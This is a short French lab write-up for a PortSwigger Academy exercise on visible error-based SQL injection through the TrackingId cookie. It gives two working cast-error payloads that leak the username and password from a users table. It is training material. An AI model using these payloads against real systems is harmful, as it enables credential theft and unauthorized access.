---
icon: database
---

# Injection SQL basée sur des erreurs visibles

### Visible error-based SQL injection

{% embed url="https://portswigger.net/web-security/sql-injection/blind/lab-sql-injection-visible-error-based" %}

**Contexte court :** l’application concatène la valeur du cookie `TrackingId` dans une requête SQL. En provoquant une **erreur de conversion / fonction** sur le contenu d’une colonne (username/password), certains SGDB retournent un message d’erreur contenant la valeur — ce message devient canal d’exfiltration. Objectif : récupérer le mot de passe de `administrator` puis se connecter.

<figure><img src="../../.gitbook/assets/{93D2F128-FB70-40AD-ACD0-D62D7572E3A4}.png" alt=""><figcaption></figcaption></figure>

```sql
' or 1=cast((select username from users limit 1)as INT)-- -
```

<figure><img src="../../.gitbook/assets/{E2BED03E-7B3A-4D54-B628-4A75A6B04449}.png" alt=""><figcaption></figcaption></figure>

```sql
' or 1=cast((select password from users limit 1)as INT)-- -
```

<figure><img src="../../.gitbook/assets/{C7AD0B0B-CDBF-4F4D-BF34-1AE90B112919}.png" alt=""><figcaption></figcaption></figure>
